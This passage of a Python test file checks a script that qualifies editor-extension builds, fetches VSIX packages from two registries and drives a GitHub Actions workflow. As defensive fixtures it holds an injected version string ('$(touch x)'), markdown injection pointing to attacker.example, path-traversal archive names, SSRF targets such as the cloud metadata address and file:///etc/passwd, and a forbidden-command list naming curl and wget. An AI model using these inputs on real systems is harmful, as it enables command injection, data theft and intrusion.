    good.write_text(json.dumps(new_claude_candidate().as_json()), encoding="utf-8")
    other = tmp_path / "claude-marketplace-win32-x64.json"
    other.write_text(json.dumps({**new_claude_candidate().as_json(), "source": "marketplace", "target": "win32-x64"}), encoding="utf-8")

    assert vq.main(["--applied-version", str(good), str(other)]) == vq.EXIT_OK
    assert capsys.readouterr().out == "2.1.336\n"
    assert vq.main(["--applied-summary", str(good), str(other)]) == vq.EXIT_OK
    assert capsys.readouterr().out.splitlines() == [
        "- Claude Code `2.1.336` (`open-vsx`, `linux-x64`): 2 listed file(s), recipes `claude-ui-exact`",
        "- Claude Code `2.1.336` (`marketplace`, `win32-x64`): 2 listed file(s), recipes `claude-ui-exact`",
    ]

    bad = tmp_path / "claude-open-vsx-darwin-x64.json"
    bad.write_text(json.dumps({**new_claude_candidate().as_json(), "version": "1.0.0 $(touch x)"}), encoding="utf-8")
    assert vq.main(["--applied-version", str(good), str(bad)]) == vq.EXIT_FAILED
    captured = capsys.readouterr()
    assert captured.out == "" and "version, source or target" in captured.err
    codex = tmp_path / "codex-open-vsx-linux-x64.json"
    codex.write_text(json.dumps(codex_candidate_data()), encoding="utf-8")
    assert vq.main(["--applied-version", str(good), str(codex)]) == vq.EXIT_FAILED


def test_a_failed_report_is_rendered_as_code_spans_and_untrusted_text_cannot_leave_them(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    def report(name: str, **fields: Any) -> None:
        (tmp_path / f"{name}.report.json").write_text(json.dumps(fields), encoding="utf-8")

    report("codex-marketplace-win32-x64", status="failed", vendor="codex", version="26.51123.101703", source="marketplace", target="win32-x64",
           anchor="codex.host.activation-end", detail="not found")
    report("codex-open-vsx-linux-x64", status="failed", vendor="codex", version="1.0`\n# @everyone [x](https://attacker.example)", source="open-vsx",
           target="linux-x64", anchor="x`y", detail="`@maintainer` see\n\n# Heading <img src=x> \u202e" + "z" * 400)
    report("codex-open-vsx-darwin-x64", status="fetch-failed", vendor="codex", source="open-vsx", target="darwin-x64", detail="timeout")
    report("codex-open-vsx-darwin-arm64", status="qualified", vendor="codex", version="1", source="open-vsx", target="darwin-arm64")
    report("claude-open-vsx-linux-x64", status="failed", vendor="claude", version="2", source="open-vsx", target="linux-x64", anchor="a", detail="b")
    (tmp_path / "codex-broken.report.json").write_text("{not json", encoding="utf-8")
    (tmp_path / "codex-list.report.json").write_text("[]", encoding="utf-8")

    assert vq.main(["--failed-summary", str(tmp_path), "other"]) == vq.EXIT_USAGE
    capsys.readouterr()
    assert vq.main(["--failed-summary", str(tmp_path), "codex"]) == vq.EXIT_OK
    lines = capsys.readouterr().out.splitlines()

    assert lines[0] == "- `26.51123.101703` (`marketplace`, `win32-x64`): anchor `codex.host.activation-end`: `not found`"
    assert lines[1].startswith("- `invalid` (`open-vsx`, `linux-x64`): anchor `invalid`: `@maintainer see # Heading <img src=x>")
    assert len(lines) == 2
    for line in lines:
        assert line.isascii() and line.count("`") % 2 == 0 and len(line) < 400
        # Outside the code spans only the fixed words of this script remain.
        assert re.sub(r"`[^`]*`", "", line) in ("-  (, ): anchor : ",)


def test_code_span_is_one_bounded_ascii_line_without_a_backtick() -> None:
    assert vq.code_span("a`b\nc\td\u202e" + "e" * 300, limit=12) == "`a b c d eeee`"
    assert vq.code_span("") == "`unknown`"
    assert vq.code_span(None) == "`None`"
    assert vq.field_span("1.2.3+build-4") == "`1.2.3+build-4`"
    assert vq.field_span("1.2.3 x") == "`invalid`"
    assert vq.field_span(7) == "`invalid`"


def test_rendered_profile_holds_vendor_text_only_as_string_literals() -> None:
    candidate = vq.derive(bundle("codex", codex_files()))
    candidate.profile["webviewNames"]["html"] = 'await x("</script>`${y}`")'

    rendered = vq.render_profile(candidate)

    assert rendered.startswith("// Proposed by scripts/vendor_qualify.py from the marketplace package for win32-x64; reviewed before merge.\n")
    assert "const CODEX_26_1120_50957: CodexProfile = {" in rendered
    body = rendered[rendered.index("{"):rendered.rindex("}") + 1]
    assert json.loads(body) == candidate.profile


# --------------------------------------------------------------------------- #
#  Reading a build
# --------------------------------------------------------------------------- #


def vsix(files: dict[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("extension.vsixmanifest", "<x/>")
        archive.writestr("extension/bin/linux-x86_64/codex", b"\0" * 2048)
        for name, data in files.items():
            archive.writestr("extension/" + name, data)
    return buffer.getvalue()


class FakeResponse:
    def __init__(self, body: bytes, headers: dict[str, str] | None = None, status: int | None = None) -> None:
        self.body, self.headers = body, headers or {}
        self.status = status if status is not None else 206 if "Content-Range" in self.headers else 200

    def read(self, amount: int = -1) -> bytes:
        return self.body if amount < 0 else self.body[:amount]

    def __enter__(self) -> Self:
        return self

    def __exit__(self, *_: object) -> None:
        return None


class Registry:
    """A stand-in for Open VSX and the Marketplace that serves one package with range requests."""

    def __init__(self, package: bytes, ranges: bool = True, fail_first: int = 0) -> None:
        self.package, self.ranges, self.fail_first, self.requests = package, ranges, fail_first, []  # type: ignore[var-annotated]
        self.queries: list[dict[str, Any]] = []

    def __call__(self, request: Any, timeout: int = 0) -> FakeResponse:
        url, headers = request.full_url, {key.lower(): value for key, value in request.header_items()}
        self.requests.append((url, headers.get("range")))
        assert timeout > 0
        if self.fail_first > 0:
            self.fail_first -= 1
            raise OSError("connection reset")
        if "extensionquery" in url:
            self.queries.append(json.loads(request.data.decode("utf-8")))
            host = "open-vsx.org/vscode/asset" if urlsplit(url).hostname == "open-vsx.org" else "openai.gallerycdn.vsassets.io"
            pre = [{"key": "Microsoft.VisualStudio.Code.PreRelease", "value": "true"}]
            package = {"assetType": "Microsoft.VisualStudio.Services.VSIXPackage", "source": f"https://{host}/codex-stable.vsix"}
            versions = [{"version": "9.9.9", "targetPlatform": "linux-arm64", "assetUri": f"https://{host}/other"},
                        # The same build published as a pre-release under another number comes first and is skipped.
                        {"version": "26.51120.50957", "targetPlatform": "win32-x64", "assetUri": f"https://{host}/pre", "properties": pre},
                        {"version": "26.51120.50957", "targetPlatform": "linux-x64", "assetUri": f"https://{host}/pre", "properties": pre},
                        {"version": "26.1120.50957", "targetPlatform": "win32-x64", "assetUri": f"https://{host}/asset", "properties": [{"key": "Other", "value": "true"}]},
                        {"version": "26.1120.50957", "targetPlatform": "linux-x64", "files": [{"assetType": "Other", "source": "https://cdn.example/x"}, package]},
                        {"version": "26.1117.41037", "targetPlatform": "win32-x64", "assetUri": f"https://{host}/older"},
                        {"version": "26.5999.1", "targetPlatform": "darwin-x64", "assetUri": f"https://{host}/pre-only", "properties": pre}]
            return FakeResponse(json.dumps({"results": [{"extensions": [{"versions": versions}]}]}).encode())
        if not self.ranges:
            return FakeResponse(self.package)
        start, end = (int(part) for part in headers["range"].removeprefix("bytes=").split("-"))
        return FakeResponse(self.package[start:end + 1], {"Content-Range": f"bytes {start}-{end}/{len(self.package)}"})


def test_fetch_reads_only_the_needed_members_through_range_requests() -> None:
    registry = Registry(vsix(codex_files()))

    fetched = vq.fetch_bundle("codex", "open-vsx", "linux-x64", opener=registry, wait=lambda _seconds: None)

    assert (fetched.version, fetched.source, fetched.target) == ("26.1120.50957", "open-vsx", "linux-x64")
    assert sorted(fetched.files) == sorted(codex_files())
    assert fetched.files["out/extension.js"] == CODEX_HOST.encode()
    assert registry.requests[0] == ("https://open-vsx.org/vscode/gallery/extensionquery", None)
    assert registry.requests[1][0] == "https://open-vsx.org/vscode/asset/codex-stable.vsix"
    assert all(header is not None for _, header in registry.requests[1:])
    assert vq.derive(fetched).profile["host"] == "H"


def test_fetch_finds_the_marketplace_package_for_the_target() -> None:
    registry = Registry(vsix(codex_files()))

    assert vq.newest_package("codex", "marketplace", "win32-x64", registry) == (
        "26.1120.50957", "https://openai.gallerycdn.vsassets.io/asset/Microsoft.VisualStudio.Services.VSIXPackage")
    with pytest.raises(vq.FetchError, match="the Marketplace returned no stable package for this target"):
        vq.newest_package("codex", "marketplace", "darwin-arm64", registry)


def test_the_stable_build_is_qualified_and_a_pre_release_is_skipped_on_both_registries() -> None:
    # Deep-pass fix: Codex publishes each build as a stable version and as a pre-release under another number. An
    # installed stable build states the stable number, so an entry for the pre-release number would never match it.
    registry = Registry(vsix(codex_files()))

    assert vq.newest_package("codex", "marketplace", "win32-x64", registry)[0] == "26.1120.50957"
    assert vq.newest_package("codex", "open-vsx", "win32-x64", registry) == (
        "26.1120.50957", "https://open-vsx.org/vscode/asset/asset/Microsoft.VisualStudio.Services.VSIXPackage")
    # The package address is the registry's own file entry when it states one.
    assert vq.newest_package("codex", "open-vsx", "linux-x64", registry) == ("26.1120.50957", "https://open-vsx.org/vscode/asset/codex-stable.vsix")
    # A target with only a pre-release has nothing to qualify.
    with pytest.raises(vq.FetchError, match="Open VSX returned no stable package for this target"):
        vq.newest_package("codex", "open-vsx", "darwin-x64", registry)
    # Version properties are requested; without them a pre-release could not be told apart.
    assert all(query["flags"] & 0x10 for query in registry.queries) and len(registry.queries) == 4
    assert [url for url, _ in registry.requests] == ["https://marketplace.visualstudio.com/_apis/public/gallery/extensionquery"] + ["https://open-vsx.org/vscode/gallery/extensionquery"] * 3


def test_a_registry_answer_is_read_within_a_size_limit(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(vq, "MAX_QUERY_BYTES", 64)

    with pytest.raises(vq.FetchError, match="larger than this script reads"):
        vq.newest_package("codex", "marketplace", "win32-x64", Registry(b""))


def test_a_failed_download_is_retried_twice_then_reported_as_fetch_failed() -> None:
    waits: list[float] = []
    recovering = Registry(vsix(codex_files()), fail_first=2)
    assert vq.fetch_bundle("codex", "open-vsx", "win32-x64", opener=recovering, wait=waits.append).version == "26.1120.50957"
    assert len(waits) == 2

    waits.clear()
    with pytest.raises(vq.FetchError, match="connection reset"):
        vq.fetch_bundle("codex", "open-vsx", "win32-x64", opener=Registry(b"", fail_first=99), wait=waits.append)
    assert len(waits) == 2


def test_a_server_without_range_support_is_a_fetch_failure_not_a_full_download() -> None:
    with pytest.raises(vq.FetchError, match="range requests"):
        vq.fetch_bundle("codex", "open-vsx", "win32-x64", opener=Registry(vsix(codex_files()), ranges=False), wait=lambda _seconds: None)


def test_only_the_two_registries_are_ever_queried() -> None:
    with pytest.raises(vq.FetchError, match="not a registry"):
        vq._get_json("https://example.com/api", Registry(b""))
    with pytest.raises(vq.FetchError, match="not a registry"):
        vq._get_json("http://open-vsx.org/api", Registry(b""))


# Review fixes on the fetch path (P2-b, P2-c).


@pytest.mark.parametrize(
    ("url", "allowed"),
    [
        ("https://open-vsx.org/api/openai/chatgpt/linux-x64/latest", True),
        ("https://openvsx.eclipsecontent.org/openai/chatgpt/linux-x64/1/file.vsix", True),
        ("https://marketplace.visualstudio.com/_apis/public/gallery/extensionquery", True),
        ("https://openai.gallerycdn.vsassets.io/extensions/openai/chatgpt/1/2/Microsoft.VisualStudio.Services.VSIXPackage", True),
        ("http://open-vsx.org/api", False),
        ("https://open-vsx.org.example.com/api", False),
        ("https://example.com/open-vsx.org", False),
        ("https://gallerycdn.vsassets.io.example.com/x", False),
        ("https://.gallerycdn.vsassets.io/x", False),
        ("https://evilgallerycdn.vsassets.io/x", False),
        ("https://169.254.169.254/latest/meta-data", False),
        ("file:///etc/passwd", False),
    ],
)
def test_only_https_to_a_registry_or_its_download_host_is_allowed(url: str, allowed: bool) -> None:
    assert vq.allowed_url(url) is allowed


def test_a_download_address_outside_the_registries_is_never_requested() -> None:
    registry = Registry(vsix(codex_files()))

    with pytest.raises(vq.FetchError, match="cdn.example is not a registry"):
        vq.RangeReader("https://cdn.example/asset/Microsoft.VisualStudio.Services.VSIXPackage", registry)

    assert registry.requests == []


def test_a_redirect_to_another_host_is_refused_and_one_to_the_download_host_is_followed() -> None:
    handler = vq.RegistryRedirects()
    request = vq.urllib.request.Request("https://open-vsx.org/api/openai/chatgpt/file.vsix", headers={"Range": "bytes=0-0"})

    with pytest.raises(vq.FetchError, match="internal.example is not a registry"):
        handler.redirect_request(request, None, 302, "Found", {}, "https://internal.example/steal")
    with pytest.raises(vq.FetchError, match="not a registry"):
        handler.redirect_request(request, None, 302, "Found", {}, "http://openvsx.eclipsecontent.org/file.vsix")

    followed = handler.redirect_request(request, None, 302, "Found", {}, "https://openvsx.eclipsecontent.org/file.vsix")
    assert followed.full_url == "https://openvsx.eclipsecontent.org/file.vsix"


class Oversharing(Registry):
    """A server that answers a range request with something other than the range."""

    def __init__(self, package: bytes, mode: str) -> None:
        super().__init__(package)
        self.mode = mode

    def __call__(self, request: Any, timeout: int = 0) -> FakeResponse:
        response = super().__call__(request, timeout)
        headers = {key.lower(): value for key, value in request.header_items()}
        if "range" not in headers or headers["range"] == "bytes=0-0":
            return response
        if self.mode == "whole":
            return FakeResponse(self.package, response.headers, status=200)
        return FakeResponse(response.body + b"x" * 4096, response.headers, status=206)


@pytest.mark.parametrize("mode", ["whole", "longer"])
def test_a_reply_that_is_not_the_requested_range_is_a_fetch_failure(mode: str) -> None:
    with pytest.raises(vq.FetchError, match="did not answer the range request as asked"):
        vq.fetch_bundle("codex", "open-vsx", "win32-x64", opener=Oversharing(vsix(codex_files()), mode), wait=lambda _seconds: None)


def test_a_download_stops_at_the_byte_limit(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(vq, "MAX_FETCH_BYTES", 64)

    with pytest.raises(vq.FetchError, match="more data than this script downloads"):
        vq.fetch_bundle("codex", "open-vsx", "win32-x64", opener=Registry(vsix(codex_files())), wait=lambda _seconds: None)


def test_an_archive_is_read_within_member_count_and_size_limits(monkeypatch: pytest.MonkeyPatch) -> None:
    many = {**codex_files(), **{f"webview/assets/app-initial-{index}.js": b"x" for index in range(vq.MAX_MEMBERS)}}
    with zipfile.ZipFile(io.BytesIO(vsix(many))) as archive, pytest.raises(vq.FetchError, match="more matching files"):
        vq.read_archive("codex", archive)

    with zipfile.ZipFile(io.BytesIO(vsix(codex_files()))) as archive:
        monkeypatch.setattr(vq, "MAX_ARCHIVE_ENTRIES", 2)
        with pytest.raises(vq.FetchError, match="lists more files"):
            vq.read_archive("codex", archive)
        monkeypatch.setattr(vq, "MAX_ARCHIVE_ENTRIES", 50_000)
        # The stated size is not trusted: the read itself stops at the limit.
        monkeypatch.setattr(vq, "MAX_MEMBER_BYTES", 16)
        with pytest.raises(vq.FetchError, match="larger than this script reads"):
            vq.read_archive("codex", archive)
        monkeypatch.setattr(vq, "MAX_MEMBER_BYTES", 64 * 1024 * 1024)
        monkeypatch.setattr(vq, "MAX_TOTAL_BYTES", 64)
        with pytest.raises(vq.FetchError, match="larger than this script reads"):
            vq.read_archive("codex", archive)


# Review fix P1-b: a member name can never leave the working copy.


@pytest.mark.parametrize(
    "name",
    [
        "webview/assets/app-initial-..\\..\\..\\outside.js",
        "webview/assets/app-initial-a\\b.js",
        "webview/assets/app-initial-...js",
        "webview/assets/use-model-settings-x/../../y.js",
        "webview/assets/app-initial-a b.js",
        "../out/extension.js",
    ],
)
def test_a_member_name_with_a_separator_or_a_parent_step_is_never_read(name: str) -> None:
    assert vq.wanted_member("codex", name) is False
    with zipfile.ZipFile(io.BytesIO(vsix({**codex_files(), name: b"planted"}))) as archive:
        assert sorted(vq.read_archive("codex", archive)) == sorted(codex_files())


def test_a_plain_asset_name_is_still_read() -> None:
    assert vq.wanted_member("codex", "webview/assets/app-initial-D3kQ_x9-.js") is True
    assert vq.wanted_member("codex", "webview/assets/use-model-settings-Bq1.js") is True
    assert vq.wanted_member("codex", "out\\extension.js") is False


@pytest.mark.parametrize("relative", ["..\\outside.js", "../outside.js", "webview/assets/app-initial-..\\..\\x.js", "a/../../outside.js", ""])
def test_no_file_is_written_outside_the_working_copy(tmp_path: Path, relative: str) -> None:
    work = tmp_path / "work"
    work.mkdir()

    with pytest.raises(vq.AnchorError, match="not a path inside the build"):
        vq.copy_path(work, relative)

    assert vq.copy_path(work, "webview/assets/app-initial-a.js") == (work / "webview" / "assets" / "app-initial-a.js").resolve()


def test_verify_refuses_a_candidate_file_name_that_leaves_the_copy_before_any_write(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    escaped = "..\\v41520-escaped.js"
    files = {**codex_files(), escaped: b"planted"}
    planted = vq.Bundle("codex", "26.1120.50957", "marketplace", "win32-x64", files)
    candidate = vq.Candidate("codex", "26.1120.50957", "marketplace", "win32-x64", {}, {escaped: "a" * 64}, ["codex-ui-exact", "codex-tab-menu"])
    monkeypatch.setattr(vq.tempfile, "tempdir", str(tmp_path))
    monkeypatch.setattr(vq, "_node_request", lambda *_: pytest.fail("the check must not start"))

    with pytest.raises(vq.AnchorError, match="not a path inside the build"):
        vq.verify(planted, candidate)

    assert list(tmp_path.rglob("*escaped*")) == []


def test_the_node_check_refuses_paths_outside_the_working_copy() -> None:
    assert 'throw new Error("A file path leaves the working copy.")' in vq.VERIFY_JS
    assert "fs.readFileSync(inside(path.join(work, relative))" in vq.VERIFY_JS
    assert 'const copy = inside(path.join(work, relative + (module ? ".patched.mjs" : ".patched.js")));' in vq.VERIFY_JS


def test_a_folder_and_a_vsix_file_read_the_same_build(tmp_path: Path) -> None:
    folder = tmp_path / "openai.chatgpt-26.1120.50957"
    for relative, data in codex_files().items():
        (folder / relative).parent.mkdir(parents=True, exist_ok=True)
        (folder / relative).write_bytes(data)
    package = tmp_path / "codex.vsix"
    package.write_bytes(vsix(codex_files()))

    from_folder = vq.load_bundle("codex", folder, "marketplace", "win32-x64")
    from_package = vq.load_bundle("codex", package, "marketplace", "win32-x64")

    assert from_folder.files == from_package.files
    assert from_folder.version == "26.1120.50957"
    with pytest.raises(vq.AnchorError, match="bundle.files"):
        vq.load_bundle("codex", tmp_path, "marketplace", "win32-x64")


# --------------------------------------------------------------------------- #
#  Command line
# --------------------------------------------------------------------------- #


def write_tree(root: Path, files: dict[str, bytes]) -> Path:
    for relative, data in files.items():
        (root / relative).parent.mkdir(parents=True, exist_ok=True)
        (root / relative).write_bytes(data)
    return root


def test_main_writes_a_report_and_a_candidate_for_a_build_that_passes(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]) -> None:
    monkeypatch.setattr(vq, "verify", passing)
    monkeypatch.setattr(vq, "recipe_inventory", no_recipes)
    monkeypatch.setattr(vq, "qualify", lambda read: vq.qualify.__wrapped__(read) if hasattr(vq.qualify, "__wrapped__") else _qualify(read))
    out = tmp_path / "out"

    code = vq.main(["--vendor", "cursor", "--bundle", str(write_tree(tmp_path / "app", CURSOR_FILES)), "--out", str(out)])

    assert code == vq.EXIT_OK
    assert capsys.readouterr().out.strip() == "Cursor 3.29.9 (cursor-app, win32-x64): candidate ready. 1 of 1 checks passed on a patched copy."
    candidate = json.loads((out / "cursor-cursor-app-win32-x64.json").read_text(encoding="utf-8"))
    assert candidate["profile"]["variant"] == "g3i"
    report = json.loads((out / "cursor-cursor-app-win32-x64.report.json").read_text(encoding="utf-8"))
    assert report["status"] == "qualified" and "candidate" not in report


def _qualify(read: vq.Bundle) -> dict[str, Any]:
    return _REAL_QUALIFY(read, passing, no_recipes)


_REAL_QUALIFY = vq.qualify


def test_main_dry_run_prints_the_build_the_candidate_and_the_result_and_writes_nothing(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(vq, "qualify", _qualify)
    out = tmp_path / "out"

    code = vq.main(["--vendor", "claude", "--bundle", str(write_tree(tmp_path / "claude", CLAUDE_CURRENT)), "--out", str(out), "--dry-run"])

    printed = capsys.readouterr().out
    assert code == vq.EXIT_OK
    assert printed.startswith("Claude Code 2.1.332 (marketplace, win32-x64): candidate ready.")
    assert "const CLAUDE_2_1_332: ClaudeProfile = {" in printed
    assert not out.exists()


def test_main_reports_a_failed_build_with_its_anchor_and_writes_no_candidate(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(vq, "qualify", _qualify)
    files = {**CLAUDE_CURRENT, "extension.js": b"changed build"}
    out = tmp_path / "out"

    code = vq.main(["--vendor", "claude", "--bundle", str(write_tree(tmp_path / "claude", files)), "--out", str(out)])

    assert code == vq.EXIT_FAILED
    assert "Anchor `claude.host.activation-end`: not found." in capsys.readouterr().out
    assert sorted(item.name for item in out.iterdir()) == ["claude-marketplace-win32-x64.report.json"]


def test_main_reports_fetch_failed_with_its_own_exit_code(monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]) -> None:
    def unreachable(*_: object, **__: object) -> vq.Bundle:
        raise vq.FetchError("connection reset")

    monkeypatch.setattr(vq, "fetch_bundle", unreachable)

    assert vq.main(["--vendor", "codex", "--source", "open-vsx", "--target", "linux-x64"]) == vq.EXIT_FETCH_FAILED
    assert capsys.readouterr().out.strip() == "Codex unknown version (open-vsx, linux-x64): fetch-failed. connection reset"


def test_main_needs_a_folder_for_cursor_and_a_vendor_for_everything_else(capsys: pytest.CaptureFixture[str]) -> None:
    assert vq.main(["--vendor", "cursor"]) == vq.EXIT_FAILED
    assert "pass --bundle with its resources/app folder" in capsys.readouterr().out
    assert vq.main([]) == vq.EXIT_USAGE


def test_main_apply_writes_a_candidate_and_rejects_a_bad_file(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]) -> None:
    patch, listed = repo_copy(tmp_path)
    monkeypatch.setattr(vq, "PATCH_SOURCE", patch)
    monkeypatch.setattr(vq, "QUALIFIED_LIST", listed)
    monkeypatch.setattr(vq.apply_candidate, "__defaults__", (patch, listed))
    good, bad = tmp_path / "good.json", tmp_path / "bad.json"
    good.write_text(json.dumps(new_claude_candidate().as_json()), encoding="utf-8")
    bad.write_text(json.dumps({**new_claude_candidate().as_json(), "vendor": "other"}), encoding="utf-8")

    assert vq.main(["--apply", str(good)]) == vq.EXIT_OK
    assert "Claude Code 2.1.336: updated vendorUiPatch.ts, qualified-builds.json" in capsys.readouterr().out
    assert vq.main(["--apply", str(good)]) == vq.EXIT_OK
    assert "already present; nothing changed" in capsys.readouterr().out
    assert vq.main(["--apply", str(bad)]) == vq.EXIT_FAILED
    assert "not valid" in capsys.readouterr().err


# --------------------------------------------------------------------------- #
#  The daily workflow
# --------------------------------------------------------------------------- #

WORKFLOW = ROOT / ".github" / "workflows" / "vendor-canary.yml"


def workflow() -> dict[Any, Any]:
    yaml = pytest.importorskip("yaml")
    return dict(yaml.safe_load(WORKFLOW.read_text(encoding="utf-8")))


def steps_text(job: dict[str, Any]) -> str:
    return "\n".join(str(step.get("run", "")) + " " + str(step.get("uses", "")) for step in job["steps"])


def test_the_workflow_runs_daily_and_on_demand_and_grants_nothing_by_default() -> None:
    data = workflow()
    triggers = data[True] if True in data else data["on"]

    assert set(triggers) == {"schedule", "workflow_dispatch"}
    assert len(triggers["schedule"]) == 1 and re.fullmatch(r"\d+ \d+ \* \* \*", triggers["schedule"][0]["cron"])
    assert data["permissions"] == {"contents": "read"}
    assert set(data["jobs"]) == {"qualify", "propose", "promises", "report-promises"}


def test_only_the_reading_job_is_cancelled_by_a_newer_run() -> None:
    # Review fix P2-e: cancelling the job that pushes a branch and opens a pull request can leave a branch without one.
    data = workflow()

    assert "concurrency" not in data
    assert data["jobs"]["qualify"]["concurrency"] == {"group": "${{ github.workflow }}-qualify-${{ github.ref }}", "cancel-in-progress": True}
    assert data["jobs"]["propose"]["concurrency"] == {"group": "${{ github.workflow }}-propose", "cancel-in-progress": False}


def test_both_jobs_work_on_the_integration_branch_and_the_pull_request_targets_it() -> None:
    # Deep-pass fix: a scheduled run starts from the default branch, and qualification is version work for develop.
    data = workflow()

    for job in data["jobs"].values():
        checkout = next(step for step in job["steps"] if str(step.get("uses", "")).startswith("actions/checkout@"))
        assert checkout["with"]["ref"] == "develop"
    propose = next(step for step in data["jobs"]["propose"]["steps"] if "gh pr create" in str(step.get("run", "")))
    assert propose["env"]["BASE_BRANCH"] == "develop"
    assert "default_branch" not in WORKFLOW.read_text(encoding="utf-8")
    assert 'gh pr create --base "$BASE_BRANCH"' in propose["run"]


def test_the_reading_job_restores_no_shared_cache() -> None:
    # Review fix P2-d: a cache is shared with other workflows of the repository; the job that reads vendor packages neither restores nor saves one.
    job = workflow()["jobs"]["qualify"]

    for step in job["steps"]:
        assert "cache" not in (step.get("with") or {}), step
        assert "actions/cache" not in str(step.get("uses", ""))


def test_the_writing_job_takes_text_only_from_validated_candidates() -> None:
    # Review fixes P2-a, P2-e and P2-g.
    text = steps_text(workflow()["jobs"]["propose"])

    assert "python -B" not in text and "<<" not in text and "import json" not in text
    assert text.count("python -I scripts/vendor_qualify.py") == 4
    # A refused candidate is not used, the other vendor is still handled, and the job ends red.
    assert 'if python -I scripts/vendor_qualify.py --apply "$candidate"; then' in text and text.rstrip().endswith('exit "$refused"')
    # Failed builds are reported for a vendor also when another of its builds produced a pull request.
    assert "continue\n            fi\n            #" not in text and text.index("gh pr create") < text.index("--failed-summary")
    assert 'version="$(python -I scripts/vendor_qualify.py --applied-version "${applied[@]}")"' in text
    assert 'python -I scripts/vendor_qualify.py --applied-summary "${applied[@]}"' in text
    assert 'python -I scripts/vendor_qualify.py --failed-summary reports/vendor "$vendor"' in text
    assert ".report.json" in text and "glob(" not in text
    # A pull request is looked up before a branch is pushed, and an existing branch is never pushed over.
    assert text.index('gh pr list --head "$branch" --state all') < text.index("git push")
    assert all(line.count("--force") == 0 for line in text.splitlines() if "git push" in line) and "push -f" not in text


def test_the_job_that_reads_vendor_packages_cannot_write_and_holds_no_credential() -> None:
    job = workflow()["jobs"]["qualify"]
    text = steps_text(job)

    assert job["permissions"] == {"contents": "read"}
    checkout = next(step for step in job["steps"] if str(step.get("uses", "")).startswith("actions/checkout@"))
    assert checkout["with"]["persist-credentials"] is False
    assert "secrets." not in WORKFLOW.read_text(encoding="utf-8").split("  propose:")[0]
    assert all("GH_TOKEN" not in (step.get("env") or {}) for step in job["steps"])
    assert "npm ci --ignore-scripts" in text
    assert "scripts/vendor_qualify.py --vendor" in text
    for value in ("codex claude", "marketplace open-vsx", "win32-x64 darwin-arm64 darwin-x64 linux-x64"):
        assert f"in {value}; do" in text


def test_the_job_that_writes_never_installs_or_runs_vendor_code() -> None:
    job = workflow()["jobs"]["propose"]
    text = steps_text(job)

    assert job["needs"] == "qualify"
    assert job["permissions"] == {"contents": "write", "pull-requests": "write", "issues": "write"}
    for forbidden in ("npm ", "setup-node", "node ", "--vendor", "curl", "wget", "unzip", "pip install"):
        assert forbidden not in text, forbidden
    assert "scripts/vendor_qualify.py --apply" in text
    assert "gh pr create" in text and "gh issue create" in text
    assert "download-artifact@" in text


def test_every_action_is_pinned_to_a_commit_and_every_job_is_bounded() -> None:
    data = workflow()

    for name, job in data["jobs"].items():
        if name == "promises":
            assert job["runs-on"] == "${{ matrix.runner }}"
            assert {leg["runner"] for leg in job["strategy"]["matrix"]["include"]} == {
                "ubuntu-latest", "macos-latest", "windows-latest",
            }
        else:
            assert job["runs-on"] == "ubuntu-latest"
        assert 0 < job["timeout-minutes"] <= 60
        for step in job["steps"]:
            if "uses" in step:
                assert re.fullmatch(r"actions/[\w-]+@[a-f0-9]{40}", step["uses"]), step["uses"]


def test_the_workflow_produces_no_required_check() -> None:
    required = json.loads((ROOT / "docs" / "policy" / "required-checks.json").read_text(encoding="utf-8"))
    contexts = {context for branch in required["branches"].values() for context in branch["contexts"]}
    data = workflow()
    names = set(data["jobs"]) | {str(job.get("name", "")) for job in data["jobs"].values()}

    assert not contexts & names


# --------------------------------------------------------------------------- #
#  Independent recipes (v4.16.6)
# --------------------------------------------------------------------------- #


def menu_only_candidate() -> vq.Candidate:
    files = codex_files(web=CODEX_WEB.replace(CODEX_BRIDGE, ""), menu=True)
    return vq.derive(bundle("codex", files))


def test_a_menu_only_candidate_is_parsed_and_carries_no_profile() -> None:
    data = menu_only_candidate().as_json()

    parsed = vq.parse_candidate(json.loads(json.dumps(data)))

    assert parsed.recipes == ["codex-tab-menu"]
    assert parsed.profile == {}
    assert list(parsed.files) == ["package.json"]
    assert vq.list_entry(parsed)["recipes"] == ["codex-tab-menu"]
    assert vq.list_entry(parsed)["files"] == {"package.json": data["files"]["package.json"]}


def test_a_menu_only_candidate_with_a_profile_or_foreign_files_is_refused() -> None:
    data = menu_only_candidate().as_json()

    with pytest.raises(ValueError, match="no profile"):
        vq.parse_candidate({**data, "profile": {"host": "H"}})
    with pytest.raises(ValueError, match="files"):
        vq.parse_candidate({**data, "files": {**data["files"], "out/extension.js": "a" * 64}})
    with pytest.raises(ValueError, match="recipes"):
        vq.parse_candidate({**data, "recipes": ["codex-tab-menu", "codex-ui-exact"]})
    with pytest.raises(ValueError, match="recipes"):
        vq.parse_candidate({**data, "recipes": []})
    exact = vq.derive(bundle("codex", codex_files())).as_json()
    with pytest.raises(ValueError, match="files"):
        vq.parse_candidate({**exact, "files": {**exact["files"], "package.json": "b" * 64}})


def test_applying_a_menu_only_candidate_writes_a_list_entry_and_no_profile(tmp_path: Path) -> None:
    patch, listed = repo_copy(tmp_path)
    before = patch.read_text(encoding="utf-8")

    changed = vq.apply_candidate(menu_only_candidate(), patch, listed)

    assert changed == ["qualified-builds.json"]
    assert patch.read_text(encoding="utf-8") == before
    entry = json.loads(listed.read_text(encoding="utf-8"))["builds"][0]
    assert entry["recipes"] == ["codex-tab-menu"] and list(entry["files"]) == ["package.json"]
    assert vq.apply_candidate(menu_only_candidate(), patch, listed) == []


def test_a_full_candidate_keeps_the_manifest_out_of_the_adapter_recipe_files(tmp_path: Path) -> None:
    candidate = vq.derive(bundle("codex", codex_files(menu=True)))
    patch, listed = repo_copy(tmp_path)

    vq.apply_candidate(candidate, patch, listed)

